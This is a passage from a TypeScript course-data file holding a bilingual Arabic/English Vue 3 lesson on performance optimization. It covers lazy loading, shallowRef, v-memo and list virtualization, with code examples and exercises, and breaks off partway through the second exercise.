import type { CourseLesson } from "@/data/course-types";

export const vueUnit3Part1Lessons: CourseLesson[] = [
  {
    slug: "vue-performance-optimization",
    titleAr: "تحسين الأداء في Vue 3 و`v-memo` و`shallowRef` والتحميل الكسول",
    titleEn: "Performance optimization in Vue 3: `v-memo`, `shallowRef`, and lazy loading",
    summaryAr:
      "منهجية هندسية لتحسين أداء تطبيقات Vue 3 (الإصدار 3.5+) تبدأ بالقياس الدقيق عبر Vue DevTools وChrome Performance قبل أي تعديل، ثم تغطي تقليص تكلفة الحزمة الأولية بالتحميل الكسول (`defineAsyncComponent` وتقسيم المسارات)، وتخفيف عبء التفاعلية العميقة عبر `shallowRef` و`shallowReactive` و`markRaw`، وتجاوز إعادة تصيير الأشجار الفرعية باستخدام `v-once` و`v-memo`، ومبادئ التصيير الافتراضي للقوائم الضخمة (List Virtualization).",
    summaryEn:
      "An engineering methodology for optimizing Vue 3 (3.5+) applications: measuring bottlenecks with Vue DevTools and Chrome Performance before optimizing, trimming initial bundle payloads via route-level code splitting and `defineAsyncComponent`, reducing deep-reactivity overhead with `shallowRef`, `shallowReactive`, and `markRaw`, skipping redundant Virtual DOM work with `v-once` and `v-memo`, and understanding list virtualization for massive datasets.",
    duration: "115 دقيقة",
    source: "https://vuejs.org/guide/best-practices/performance.html",
    prerequisitesAr: [
      "إتقان نظام التفاعلية في Vue 3 (`ref` و`reactive` و`computed`) وبنية `<script setup lang=\"ts\">`.",
      "فهم دورة حياة المكوّنات، والتصيير الشرطي والقوائم (`v-for` مع `:key`)، وأساسيات Vue Router 4.",
    ],
    prerequisitesEn: [
      "Proficiency with Vue 3 reactivity (`ref`, `reactive`, `computed`) and `<script setup lang=\"ts\">`.",
      "Familiarity with component lifecycles, keyed `v-for` lists, and Vue Router 4 basics.",
    ],
    objectivesAr: [
      "تطبيق قاعدة «القِياس قبل التحسين» باستخدام Vue DevTools Timeline وChrome Performance ومؤشرات Core Web Vitals لتحديد عنق الزجاجة الفعلي.",
      "تقليص حجم الحزمة الأولية وتحسين زمن العرض الأول (FCP/LCP) عبر تقسيم الشيفرة على مستوى المسارات و`defineAsyncComponent`.",
      "اختيار `shallowRef` و`shallowReactive` و`markRaw` لتفادي تكلفة الـ Proxy العميق على مجموعات البيانات الضخمة أو كائنات المكتبات الخارجية.",
      "تسريع تحديثات القوائم والعناصر الثابتة باستعمال `v-once` و`v-memo` وتثبيت استقرار الخصائص (Props Stability) لمنع إعادة التصيير غير الضرورية.",
      "فهم آلية التصيير الافتراضي للقوائم (List Virtualization) ومتى تصبح ضرورية عند تجاوز مئات أو آلاف الصفوف في الـ DOM.",
    ],
    objectivesEn: [
      "Apply the measure-first discipline using Vue DevTools Timeline, Chrome Performance, and Core Web Vitals to isolate real bottlenecks.",
      "Shrink initial bundle size and improve FCP/LCP using route-level code splitting and `defineAsyncComponent`.",
      "Apply `shallowRef`, `shallowReactive`, and `markRaw` to avoid deep Proxy traversal on large immutable datasets or third-party class instances.",
      "Eliminate redundant Virtual DOM diffing using `v-once`, `v-memo`, and stable props patterns.",
      "Explain list virtualization architecture and recognize when rendering only the visible viewport window becomes mandatory.",
    ],
    explanationAr: [
      "يمتاز Vue 3 بأداء افتراضي مرتفع بفضل المصرّف الذكي للقوالب (Compiler-Informed Virtual DOM) الذي يرفع العقد الثابتة (Static Hoisting) ويعلّم العقد الديناميكية بأعلام التحديث (Patch Flags) كي يتخطّى معظم شجرة الـ DOM عند التحديث. لهذا السبب، فإن أول قاعدة في هندسة الأداء هي **القياس قبل التحسين (Measure Before Optimizing)**: التحسين المبكّر دون دليل يضيف تعقيدًا وصعوبة في الصيانة وقد يُدخل أخطاء خفية في التفاعلية دون أثر حقيقي يشعر به المستخدم.",
      "ينقسم أداء تطبيقات الويب الحديثة إلى محورين رئيسيين: **أداء التحميل (Page Load Performance)** ويُقاس بمؤشرات مثل LCP وFCP وحجم حزمة JavaScript الأولية، و**أداء التحديث (Update Performance)** ويُقاس بزمن الاستجابة لتفاعل المستخدم (INP) ومعدل الإطارات (FPS) أثناء التمرير أو التصفية. لكل محور أدواته الخاصة؛ فتقسيم الحزم يعالج التحميل، بينما يعالج `shallowRef` و`v-memo` والتصيير الافتراضي بطء التحديث.",
      "تنشأ أغلب مشاكل أداء التحديث في Vue من مصدرين: الأول هو تغليف آلاف الكائنات المتداخلة بـ `Proxy` عميق دون حاجة، مع أن البيانات تُستبدل بالكامل من الـ API ولا تُعدّل خصائصها الداخلية موضعيًا؛ وهنا يقدّم `shallowRef` و`shallowReactive` توفيرًا ضخمًا في الذاكرة وزمن المعالج. والمصدر الثاني هو إعادة تصيير مئات المكوّنات الأبناء عند تغيّر قيمة واحدة (مثل تحديد صف في جدول)، وهو ما يُعالج بضبط **استقرار الخصائص (Props Stability)** أو باستخدام التوجيه الدقيق `v-memo`.",
      "أما عندما يحتاج التطبيق إلى عرض آلاف العناصر في وقت واحد (مثل سجل معاملات أو جدول بيانات من 10,000 صف)، فلن يكفي تحسين JavaScript وحده لأن المتصفح نفسه يختنق بحساب التخطيط (Layout) والأنماط (Style Recalculation) لعشرات آلاف عقد الـ DOM. في هذه الحالة نلجأ إلى **التصيير الافتراضي (List Virtualization)** الذي لا يضع في الـ DOM سوى الصفوف الظاهرة داخل نافذة العرض زائد هامش أمان صغير (Overscan)، مع محاكاة الارتفاع الكلي للحاوية.",
    ],
    explanationEn: [
      "Vue 3 ships with a compiler-informed Virtual DOM that performs static hoisting and emits patch flags so runtime updates skip static subtrees automatically. Consequently, the golden rule of performance engineering is **measure before optimizing**: premature micro-optimizations complicate code and introduce subtle reactivity bugs without moving user-facing metrics.",
      "Web performance splits into two distinct planes: **page-load performance** (FCP, LCP, initial JavaScript parse/execute cost) and **update performance** (Interaction to Next Paint / INP, frame rate during scrolling or filtering). Route-level code splitting and async components solve load bottlenecks, whereas `shallowRef`, props stability, `v-memo`, and list virtualization solve runtime update bottlenecks.",
      "Most Vue update bottlenecks stem from two root causes. First, deep reactivity (`ref`/`reactive`) recursively wraps every nested object in a `Proxy`, which is wasteful when a large dataset from an API is replaced wholesale rather than mutated deeply—here `shallowRef` and `shallowReactive` drastically cut memory and CPU overhead. Second, passing unstable values causes every child row in a list to re-render when only one item changes—a problem solved by stabilizing props or applying `v-memo`.",
      "Finally, when a screen must display thousands of records simultaneously (such as a 10,000-row ledger), optimizing Vue diffing alone cannot save the browser from layout and style-recalculation bottlenecks across tens of thousands of DOM nodes. **List virtualization** resolves this by mounting only the rows currently visible in the scroll viewport plus a small overscan buffer while preserving accurate scrollbar geometry.",
    ],
    sections: [
      {
        title: {
          ar: "القياس قبل التحسين وتقسيم الحزم عبر `defineAsyncComponent` والمسارات الكسولة",
          en: "Measuring first and shrinking bundles with route splitting and `defineAsyncComponent`",
        },
        paragraphs: {
          ar: [
            "قبل تعديل أي سطر، افتح **Vue DevTools (تبويب Timeline)** ولوحة **Chrome DevTools Performance** على نسخة إنتاج (`pnpm build && pnpm preview`) وليس على خادم التطوير؛ لأن نسخة التطوير تتضمن تحذيرات وفحوصًا إضافية تُبطئ القياس بشكل مضلّل. افحص أيضًا خريطة الحزم (Bundle Analyzer) لاكتشاف المكتبات الضخمة التي تسللت إلى الحزمة الابتدائية مثل مكتبات الرسوم البيانية أو محرّرات النصوص.",
            "يُعدّ التحميل الكسول أعلى وسيلة تأثيرًا في تسريع التحميل الأولي: افصل كل صفحة عبر `() => import(...)` في Vue Router، واستخدم `defineAsyncComponent` للمكوّنات الثقيلة داخل الصفحة (مثل لوحة رسوم بيانية أو نافذة تصدير PDF) التي لا تظهر إلا عند تفاعل المستخدم، مع تحديد `loadingComponent` و`errorComponent` و`delay` و`timeout` لتجربة سلسة.",
          ],
          en: [
            "Always profile a **production build** (`pnpm build && pnpm preview`) using Vue DevTools Timeline and Chrome Performance—development builds include extra runtime warnings that skew timings. Inspect bundle composition as well to spot heavy third-party dependencies (charts, rich-text editors, PDF generators) pulled into the initial chunk.",
            "Code splitting yields the largest load-time wins: combine lazy route imports (`() => import(...)`) with `defineAsyncComponent` for heavy below-the-fold or modal widgets. Supply `loadingComponent`, `errorComponent`, `delay`, and `timeout` so network latency and chunk-fetch failures degrade gracefully.",
          ],
        },
        code: {
          language: "vue",
          snippet: `<script setup lang="ts">
import { defineAsyncComponent, ref } from "vue";
import ChartSkeleton from "@/components/ChartSkeleton.vue";
import ChartErrorFallback from "@/components/ChartErrorFallback.vue";

// Loaded in a separate Vite chunk ONLY when showAnalytics becomes true
const RevenueAnalyticsChart = defineAsyncComponent({
  loader: () => import("@/components/analytics/RevenueAnalyticsChart.vue"),
  loadingComponent: ChartSkeleton,
  errorComponent: ChartErrorFallback,
  delay: 150, // Avoid flashing skeleton on fast connections
  timeout: 8000,
  onError(error, retry, fail, attempts) {
    if (attempts <= 2 && error.message.includes("Failed to fetch")) {
      retry();
    } else {
      fail();
    }
  },
});

const showAnalytics = ref(false);
</script>

<template>
  <section class="dashboard-panel">
    <button type="button" @click="showAnalytics = !showAnalytics">
      {{ showAnalytics ? "Hide Analytics" : "Load Analytics Chart" }}
    </button>

    <RevenueAnalyticsChart v-if="showAnalytics" />
  </section>
</template>`,
          explanation: {
            ar: "لا يُحمَّل مكوّن الرسوم البيانية الثقيل ومكتباته إلا عند نقر المستخدم على الزر، مع مؤشر تحميل ذكي بعد 150ms وإعادة محاولة تلقائية مرتين عند انقطاع الشبكة.",
            en: "The heavy charting component and its dependencies remain outside the initial bundle until requested, featuring a 150 ms anti-flicker delay, timeout handling, and bounded retries.",
          },
          expectedOutput:
            "Initial bundle excludes the charting chunk; clicking the button fetches the async chunk on demand, displays ChartSkeleton if >150ms, and retries transient network errors up to 2 times.",
        },
      },
      {
        title: {
          ar: "تخفيف التفاعلية العميقة بـ `shallowRef` و`shallowReactive` و`markRaw`",
          en: "Reducing deep reactivity overhead with `shallowRef`, `shallowReactive`, and `markRaw`",
        },
        paragraphs: {
          ar: [
            "عند وضع مصفوفة تحتوي على 5,000 سجل معقّد داخل `ref()`، يمرّ Vue على الكائنات المتداخلة لتغليفها بـ `Proxy` عند الوصول إليها. إذا كانت هذه المصفوفة تُقرأ فقط للعرض وتُستبدل بالكامل عند إعادة الجلب من الخادم أو عند الفرز، فإن التفاعلية العميقة تُهدر وقت المعالج والذاكرة بلا فائدة. استخدام `shallowRef<readonly Transaction[]>([])` يتتبع فقط إعادة إسناد `.value` نفسه، ما يجعل التحديث فوريًا.",
            "بالمثل، إذا كنت تخزّن كائنًا خارجيًا غنيًا بالحالة الداخلية مثل خريطة Mapbox أو محرّر CodeMirror أو مشهد Three.js داخل حالة مكوّن، فلا تسمح لـ Vue بتغليفه بـ `Proxy` لأن ذلك قد يكسر الخصائص الخاصة (Private Fields) ويُبطئ الأداء؛ استخدم `shallowRef` أو وسّمه بـ `markRaw()` ليتجاهله نظام التفاعلية نهائيًا. وعند الحاجة لتعديل داخلي نادر مع `shallowRef` يمكن استدعاء `triggerRef()` صراحةً.",
          ],
          en: [
            "Storing a 5,000-row API payload inside a standard `ref()` causes Vue to deeply proxy nested objects as they are accessed. When records are immutable snapshots replaced wholesale on refetch or sort, `shallowRef<readonly Transaction[]>([])` tracks only `.value` reassignment—eliminating thousands of Proxy allocations.",
            "Similarly, third-party class instances (chart canvases, map engines, WebSocket clients, CodeMirror editors) should never be deeply proxied because Proxies degrade frame budgets and can break ES private class fields (`#field`). Hold them in `shallowRef` or mark them with `markRaw()`. When an in-place mutation on a `shallowRef` is truly needed, call `triggerRef()` explicitly.",
          ],
        },
        code: {
          language: "vue",
          snippet: `<script setup lang="ts">
import { computed, shallowRef } from "vue";

interface CatalogEntry {
  readonly id: number;
  readonly sku: string;
  readonly priceCents: number;
}

// Tracks ONLY reassignment of catalog.value — nested rows stay plain JS objects
const catalog = shallowRef<readonly CatalogEntry[]>([]);
const query = shallowRef("");

async function loadCatalog(): Promise<void> {
  const response = await fetch("/api/v1/catalog?limit=2000");
  if (!response.ok) return;
  const rows: CatalogEntry[] = await response.json();
  // Immutable replacement triggers reactive consumers exactly once
  catalog.value = Object.freeze(rows);
}

const filteredCatalog = computed(() => {
  const q = query.value.trim().toLowerCase();
  if (!q) return catalog.value;
  return catalog.value.filter((item) => item.sku.toLowerCase().includes(q));
});
</script>

<template>
  <section>
    <button type="button" @click="loadCatalog">Load 2,000 SKUs</button>
    <input v-model="query" type="search" placeholder="Filter by SKU..." />
    <p>Matching items: {{ filteredCatalog.length }}</p>
  </section>
</template>`,
          explanation: {
            ar: "يحفظ `shallowRef` مصفوفة الكتالوج ككائنات JavaScript خام دون تغليف Proxy عميق، ويُشغّل التحديث عبر الاستبدال غير القابل للتعديل (Immutable Replacement) فقط.",
            en: "`shallowRef` stores the frozen API snapshot as plain JS objects with zero deep Proxy overhead, triggering reactivity solely on `.value` replacement.",
          },
          expectedOutput:
            "Loads and filters 2,000 immutable records without creating nested Proxy wrappers, keeping heap footprint and filter latency minimal.",
        },
        table: {
          title: {
            ar: "مقارنة أدوات تحسين التفاعلية والتصيير في Vue 3",
            en: "Comparison of Vue 3 reactivity and rendering optimization tools",
          },
          headers: {
            ar: ["الأداة / التوجيه", "المشكلة التي تعالجها", "الاستخدام المثالي", "الخطر عند إساءة الاستخدام"],
            en: ["Tool / Directive", "Bottleneck solved", "Ideal use case", "Risk if misused"],
          },
          rows: [
            {
              cellsAr: [
                "`defineAsyncComponent` / مسارات كسولة",
                "كِبر حجم حزمة JS الأولية وبطء FCP/LCP",
                "الصفحات الثانوية والرسوم البيانية والنوافذ المنبثقة الثقيلة",
                "تقطيع مفرط لمكوّنات صغيرة جدًا يزيد عدد طلبات الشبكة",
              ],
              cellsEn: [
                "`defineAsyncComponent` / lazy routes",
                "Large initial JS bundle and slow FCP/LCP",
                "Non-critical views, charts, editors, and modals",
                "Over-splitting tiny components increases HTTP waterfall overhead",
              ],
            },
            {
              cellsAr: [
                "`shallowRef` / `shallowReactive`",
                "تكلفة الـ Proxy العميق على هياكل بيانات كبيرة",
                "قوائم قراءة فقط من الـ API أو مراجع مكتبات خارجية",
                "تعديل خاصية داخلية مباشرة دون إعادة إسناد `.value` لن يحدّث الواجهة",
              ],
              cellsEn: [
                "`shallowRef` / `shallowReactive`",
                "Deep Proxy memory and CPU cost on large graphs",
                "Immutable API datasets or external library instances",
                "Mutating nested properties directly silently fails to trigger UI updates",
              ],
            },
            {
              cellsAr: [
                "`v-once`",
                "إعادة فحص أجزاء ثابتة لا تتغير طوال عمر المكوّن",
                "شروط الخدمة أو ترويسات ثابتة تُحسَب مرة واحدة فقط",
                "تجميد بيانات كان يُفترض تحديثها لاحقًا (مثل تبديل اللغة)",
              ],
              cellsEn: [
                "`v-once`",
                "Re-diffing static subtrees that never change after mount",
                "One-time rendered terms, static banners, or immutable badges",
                "Freezes content that actually needs updates (e.g., locale switches)",
              ],
            },
            {
              cellsAr: [
                "`v-memo=\"[...]\"`",
                "إعادة تصيير مئات الصفوف في `v-for` عند تغيّر صف واحد",
                "جداول وقوائم ضخمة (>1,000 صف) مع حالة تحديد صف نشط",
                "نسيان تبعية داخل مصفوفة `v-memo` يؤدي لعرض واجهة قديمة (Stale UI)",
              ],
              cellsEn: [
                "`v-memo=\"[...]\"`",
                "Re-rendering hundreds of `v-for` rows when one row changes",
                "Large lists (>1,000 rows) with active-row selection",
                "Omitting a dependency from the memo array produces stale UI",
              ],
            },
            {
              cellsAr: [
                "List Virtualization",
                "اختناق الـ DOM بآلاف العناصر وتدهور التمرير",
                "قوائم وجداول تضم آلاف السجلات القابلة للتمرير",
                "تعقيد الوصولية والبحث (`Ctrl+F`) إن لم تُضبط أدوار ARIA جيدًا",
              ],
              cellsEn: [
                "List Virtualization",
                "DOM bloat and layout/paint jank on thousands of nodes",
                "Scrollable ledgers, logs, and grids with thousands of items",
                "Breaks native find-in-page and screen readers if ARIA row counts are omitted",
              ],
            },
          ],
        },
      },
      {
        title: {
          ar: "تجاوز إعادة التصيير عبر `v-once` و`v-memo` واستقرار الخصائص",
          en: "Skipping Virtual DOM work with `v-once`, `v-memo`, and props stability",
        },
        paragraphs: {
          ar: [
            "قبل القفز إلى `v-memo`، تحقق من **استقرار الخصائص (Props Stability)**. تخيّل قائمة من 500 صف يمرّر فيها الأب `:active-id=\"selectedId\"` إلى كل مكوّن ابن؛ عند النقر على صف جديد تتغير قيمة `selectedId` فيُعاد تصيير جميع الـ 500 ابن! الحل الأبسط والأكثر أناقة هو تمرير قيمة منطقية مستقرة `:is-selected=\"item.id === selectedId\"`؛ عندها تتغيّر الخاصية في صفّين فقط (السابق والجديد) فيتخطى Vue الـ 498 صفًا الأخرى تلقائيًا.",
            "أما في القوائم الكبيرة التي لا تستخدم مكوّنًا فرعيًا لكل صف أو تحتوي شجرة قالب كثيفة، فيأتي التوجيه **`v-memo=\"[dep1, dep2]\"`**: يحفظ Vue الشجرة الفرعية ولا يعيد تصييرها إلا إذا تغيّرت إحدى القيم في المصفوفة. وعند تمرير مصفوفة فارغة `v-memo=\"[]\"` يصبح مكافئًا وظيفيًا لـ `v-once` الذي يصيّر العنصر مرة واحدة فقط ويتجاهله في كل تحديث لاحق.",
          ],
          en: [
            "Before reaching for `v-memo`, audit **props stability**. If a parent passes `:active-id=\"selectedId\"` to 500 child row components, clicking a new row changes that prop on every single child, forcing 500 re-renders. Passing `:is-selected=\"item.id === selectedId\"` instead keeps the boolean prop identical on 498 rows so Vue updates only the deselected row and the newly selected row.",
            "When rendering dense inline `v-for` rows (>1,000 items) where even Virtual DOM creation adds measurable cost, `v-memo=\"[item.id === selectedId, item.status]\"` memoizes the entire subtree and skips VNode creation and diffing whenever every dependency matches its previous value. Passing `v-once` (equivalent to `v-memo=\"[]\"`) renders a subtree once and permanently skips future updates.",
          ],
        },
        code: {
          language: "vue",
          snippet: `<script setup lang="ts">
import { ref, shallowRef } from "vue";

interface LogRow {
  readonly id: number;
  readonly message: string;
  readonly level: "info" | "warn" | "error";
}

const rows = shallowRef<readonly LogRow[]>(
  Array.from({ length: 1500 }, (_, i) => ({
    id: i + 1,
    message: \`Event #\${i + 1} processed\`,
    level: i % 10 === 0 ? "warn" : "info",
  })),
);

const selectedId = ref<number | null>(null);
</script>

<template>
  <section class="log-viewer">
    <!-- Rendered once; Vue never re-diffs this static notice -->
    <header v-once>
      <h2>Production Audit Stream</h2>
      <p>Click any entry to inspect its metadata.</p>
    </header>

    <ul role="listbox" aria-label="Audit logs">
      <!-- Only the previously selected row and newly selected row re-render -->
      <li
        v-for="row in rows"
        :key="row.id"
        v-memo="[row.id === selectedId, row.level, row.message]"
        role="option"
        :aria-selected="row.id === selectedId"
        :class="{ selected: row.id === selectedId }"
        @click="selectedId = row.id"
      >
        <span>[{{ row.level.toUpperCase() }}]</span>
        <span>{{ row.message }}</span>
      </li>
    </ul>
  </section>
</template>`,
          explanation: {
            ar: "يُجمد `v-once` الترويسة الثابتة، بينما يضمن `v-memo` على كل صف في القائمة ألا يُعاد تصيير سوى الصفين المتأثرين بتغيّر `selectedId`.",
            en: "`v-once` skips the static header permanently, while `v-memo` ensures toggling `selectedId` across 1,500 rows updates only the 2 rows whose memoized boolean actually changed.",
          },
          expectedOutput:
            "Selecting row #42 updates only row #42 (and the previously selected row) instead of diffing all 1,500 list items.",
        },
      },
      {
        title: {
          ar: "مفهوم التصيير الافتراضي للقوائم (List Virtualization) وحدود البيانات الآمنة",
          en: "List virtualization concepts and safe data boundaries",
        },
        paragraphs: {
          ar: [
            "يعتمد التصيير الافتراضي (Windowing / Virtualization) على فكرة هندسية بسيطة وفعّالة: إذا كان ارتفاع كل صف `44px` وكان ارتفاع نافذة التمرير `440px`، فالمستخدم لا يرى أكثر من 10 صفوف في اللحظة الواحدة. نحسب فهرس البداية `startIndex = Math.floor(scrollTop / rowHeight)` ونهاية النافذة مع هامش علوي وسفلي (مثل 4 صفوف Overscan)، ثم نعرض شريحة `items.slice(start, end)` فقط داخل حاوية ذات ارتفاع كلي `totalHeight = items.length * rowHeight` مزاحة بـ `transform: translateY(...)`.",
            "في المشاريع الإنتاجية يُنصح باستخدام مكتبة مُختبرة مثل `@tanstack/vue-virtual` أو `vue-virtual-scroller` لدعم الصفوف متغيرة الارتفاع، كما يجب تذكّر أن **التصيير الافتراضي ليس بديلًا عن الترقيم على الخادم (Server-Side Pagination)**؛ إرسال 100,000 سجل كامل إلى المتصفح يرهق الشبكة والذاكرة ويفتح بابًا لهجمات استنزاف الموارد (DoS).",
          ],
          en: [
            "List virtualization (windowing) follows a straightforward geometric model: if each row is `44px` tall inside a `440px` scroll viewport, only 10 rows are visible at once. On scroll, compute `startIndex = Math.floor(scrollTop / rowHeight)` plus a small overscan buffer (e.g., 4 rows above and below), render only `items.slice(start, end)`, and position that slice with `transform: translateY(...)` inside a spacer sized to `items.length * rowHeight`.",
            "For variable-height rows and production edge cases, libraries such as `@tanstack/vue-virtual` handle dynamic measurements reliably. Crucially, virtualization optimizes DOM rendering—it never replaces server-side pagination or bounded API queries.",
          ],
        },
        code: {
          language: "vue",
          snippet: `<script setup lang="ts">
import { computed, ref } from "vue";

interface RowItem {
  readonly id: number;
  readonly label: string;
}

const { items, rowHeight = 44, viewportHeight = 352 } = defineProps<{
  items: readonly RowItem[];
  rowHeight?: number;
  viewportHeight?: number;
}>();

const overscan = 4;
const scrollTop = ref(0);

const totalHeight = computed(() => items.length * rowHeight);
const startIndex = computed(() =>
  Math.max(0, Math.floor(scrollTop.value / rowHeight) - overscan),
);
const visibleCount = computed(() => Math.ceil(viewportHeight / rowHeight) + overscan * 2);
const endIndex = computed(() => Math.min(items.length, startIndex.value + visibleCount.value));
const visibleItems = computed(() => items.slice(startIndex.value, endIndex.value));
const offsetY = computed(() => startIndex.value * rowHeight);

function onScroll(event: Event): void {
  const target = event.currentTarget as HTMLElement;
  scrollTop.value = target.scrollTop;
}
</script>

<template>
  <div
    class="virtual-viewport"
    role="list"
    :aria-rowcount="items.length"
    :style="{ height: \`\${viewportHeight}px\`, overflowY: 'auto' }"
    @scroll.passive="onScroll"
  >
    <div :style="{ height: \`\${totalHeight}px\`, position: 'relative' }">
      <div :style="{ transform: \`translateY(\${offsetY}px)\` }">
        <div
          v-for="(item, idx) in visibleItems"
          :key="item.id"
          role="listitem"
          :aria-posinset="startIndex + idx + 1"
          :aria-setsize="items.length"
          :style="{ height: \`\${rowHeight}px\` }"
        >
          {{ item.label }}
        </div>
      </div>
    </div>
  </div>
</template>`,
          explanation: {
            ar: "تُظهر الشيفرة آلية التصيير الافتراضي كاملة باستخدام `@scroll.passive` وإزاحة GPU عبر `translateY` وخصائص ARIA (`aria-rowcount`, `aria-posinset`, `aria-setsize`) للحفاظ على الوصولية.",
            en: "Demonstrates fixed-height list virtualization using `@scroll.passive`, GPU-composited `translateY` positioning, and ARIA set attributes so screen readers know the full list size.",
          },
          expectedOutput:
            "Renders ~16 DOM nodes at any moment even when `items` contains 10,000 entries, keeping scrolling smooth at 60 FPS.",
        },
        callout: {
          kind: "security",
          title: {
            ar: "تنبيه أمني: تحسين الأداء لا يبرّر كشف الأسرار أو إزالة حدود الخادم",
            en: "Security note: performance tuning must never leak secrets or bypass server limits",
          },
          body: {
            ar: "عند استخدام `defineAsyncComponent` أو `import()` الديناميكي، لا تمرّر مسارًا يتحكم فيه المستخدم مباشرةً (مثل `import(userInput)`) لتجنب تحميل وحدات غير مقصودة؛ استخدم خريطة مسموح بها ثابتة (Allowlist). كذلك لا ترفع تقارير تحليل الحزم أو خرائط المصدر (Source Maps) إلى خادم عام في الإنتاج لأنها تكشف البنية الداخلية للشيفرة، ولا تعتمد على التصيير الافتراضي في الواجهة بديلًا عن فرض حدود الترقيم (`limit`/`offset`) ومعدل الطلبات على الخادم لحماية الـ API من استنزاف الموارد.",
            en: "Never pass user-controlled strings into dynamic `import()` or `defineAsyncComponent` loaders—always map keys through a static allowlist. Keep production source maps and bundle-analyzer reports out of public web roots so internal implementation details are not exposed, and always enforce pagination limits and rate limiting on the backend rather than shipping unbounded datasets to a virtualized client list.",
          },
        },
      },
    ],
    pitfalls: [
      {
        kind: "warning",
        title: {
          ar: "تعديل خاصية متداخلة داخل `shallowRef` وتوقّع تحديث الواجهة تلقائيًا",
          en: "Mutating a nested property inside `shallowRef` and expecting reactivity",
        },
        body: {
          ar: "تنفيذ `catalog.value.push(newItem)` أو `catalog.value[0].price = 10` على `shallowRef` لن يطلق أي تحديث في Vue لأن التتبع سطحي على `.value` فقط. استبدل المرجع بالكامل (`catalog.value = [...catalog.value, newItem]`) أو استدعِ `triggerRef(catalog)` في الحالات الاستثنائية.",
          en: "Calling `catalog.value.push(item)` or mutating `catalog.value[0].price` on a `shallowRef` silently skips UI updates because only `.value` reassignment is tracked. Replace the reference immutably (`catalog.value = [...catalog.value, item]`) or call `triggerRef(catalog)` when intentional.",
        },
      },
      {
        kind: "warning",
        title: {
          ar: "إهمال إحدى التبعيات داخل مصفوفة `v-memo` ما يسبب واجهة متجمّدة (Stale UI)",
          en: "Omitting a reactive dependency from `v-memo`, causing stale UI",
        },
        body: {
          ar: "إذا عرض الصف داخل `v-memo=\"[item.id === selectedId]\"` أيضًا السعر `item.price` أو لغة الواجهة `locale`، فإن تغيّر السعر أو اللغة لن يظهر للمستخدم لأن `v-memo` سيتخطى التحديث! تأكد من إدراج كل قيمة ديناميكية معروضة داخل الشجرة الفرعية في مصفوفة `v-memo`، ولا تستخدم `v-memo` إلا بعد إثبات وجود عنق زجاجة بالقياس.",
          en: "If a `v-memo=\"[item.id === selectedId]\"` subtree also renders `item.price` or a translated label, price or locale updates will be skipped and the UI will go stale. Include every reactive value referenced inside the memoized block, and apply `v-memo` only after profiling proves a bottleneck.",
        },
      },
    ],
    exercises: [
      {
        title: {
          ar: "تمرين 1: تحويل مكوّن قائمة بطيء إلى تصميم مستقر الخصائص مع `shallowRef`",
          en: "Exercise 1: Refactor a slow list component using `shallowRef` and props stability",
        },
        prompt: {
          ar: "لديك قائمة منتجات ضخمة تُجلب من الخادم ولا تُعدّل عناصرها موضعيًا، ومكوّن ابن `ProductRow` يستقبل حاليًا `selectedProductId` كاملًا مما يُعيد تصيير جميع الصفوف عند كل نقرة. أعد كتابة المكوّن الأب باستخدام `shallowRef` مع تمرير خاصية منطقية مستقرة `:is-selected` للابن.",
          en: "You have a large read-only product list fetched from an API where every `ProductRow` currently receives `selectedProductId`, re-rendering all rows on every click. Refactor the parent using `shallowRef` and pass a stable boolean `:is-selected` prop instead.",
        },
        requirements: {
          ar: [
            "خزّن المصفوفة في `shallowRef<readonly Product[]>([])` وحدّثها بالاستبدال الكامل.",
            "مرّر `:is-selected=\"product.id === selectedId\"` بدل تمرير `selectedId` للابن.",
            "أضف زرًا لتحديث القائمة يستبدل المصفوفة بمرجع جديد.",
          ],
          en: [
            "Store products in `shallowRef<readonly Product[]>([])` and update via immutable replacement.",
            "Pass `:is-selected=\"product.id === selectedId\"` instead of `selectedId` to `ProductRow`.",
            "Provide a refresh handler that replaces `products.value` with a new array reference.",
          ],
        },
        hint: {
          ar: "عندما تتغير `selectedId`، تتغير نتيجة المقارنة `product.id === selectedId` في صفين فقط؛ وبالتالي يتخطى Vue إعادة تصيير باقي الصفوف دون الحاجة حتى إلى `v-memo`.",
          en: "When `selectedId` changes, `product.id === selectedId` flips for at most two rows, letting Vue skip re-rendering every other `ProductRow` automatically.",
        },
        solution: {
          language: "vue",
          code: `<script setup lang="ts">
import { ref, shallowRef } from "vue";
import ProductRow from "@/components/ProductRow.vue";

interface Product {
  readonly id: number;
  readonly name: string;
  readonly priceCents: number;
}

const products = shallowRef<readonly Product[]>([]);
const selectedId = ref<number | null>(null);

async function refreshProducts(): Promise<void> {
  const res = await fetch("/api/v1/products?limit=500");
  if (!res.ok) return;
  const data: Product[] = await res.json();
  products.value = Object.freeze(data);
}
</script>

<template>
  <section>
    <button type="button" @click="refreshProducts">Reload Catalog</button>
    <ul>
      <ProductRow
        v-for="product in products"
        :key="product.id"
        :product="product"
        :is-selected="product.id === selectedId"
        @select="selectedId = product.id"
      />
    </ul>
  </section>
</template>`,
          explanation: {
            ar: "يقلّص `shallowRef` تكلفة الـ Proxy للمصفوفة، بينما تضمن `:is-selected` استقرار الخصائص فلا يُعاد تصيير سوى الصفين اللذين تبدّلت حالتهما.",
            en: "`shallowRef` avoids deep Proxies on the product list, and passing `:is-selected` guarantees props stability so at most two child rows re-render per selection.",
          },
        },
      },
      {
        title: {
          ar: "تمرين 2: تحميل كسول آمن للمكوّنات الثقيلة باستخدام قائمة مسموح بها (Allowlist)",
          en: "Exercise 2: Build a safe allowlisted lazy loader with `defineAsyncComponent`",
        },
        prompt: {
          ar: "أنشئ مكوّنًا يتيح للمستخدم التبديل بين ثلاث أدوات ثقيلة (`'chart' | 'table' | 'export'`) بحيث يُحمّل كل مكوّن كسولًا عبر `defineAsyncComponent` من خريطة ثابتة (Allowlist)، مع عرض مكوّن تحميل `PanelSpinner` بعد 200ms ومعالجة خطأ التحميل.",
          en: "Create a component switching among three heavy tools (`'chart' | 'table' | 'export'`), loading each via `defineAsyncComponent` from a static allowlist map with a 200 ms `PanelSpinner` delay and an error fallback.",
        },
        requirements: {
          ar: [
            "عرّف نوعًا union مقيدًا `type ToolKey = 'chart' | 'table' | 'export'`.",
            "اربط كل مفتاح بـ `defineAsyncComponent` في سجل ثابت `Record<ToolKey, Component>`.",
            "استخدم `<component :is=\"activeComponent\" />` لعرض الأداة النشطة دون تمرير أي سلسلة مستخدم إلى `import()`.",
          ],
          en: [
            "Define a strict union `type ToolKey = 'chart' | 'table' | 'export'`.",
            "Map each key to a `defineAsyncComponent` inside a static `Record<ToolKey, Component>`.",
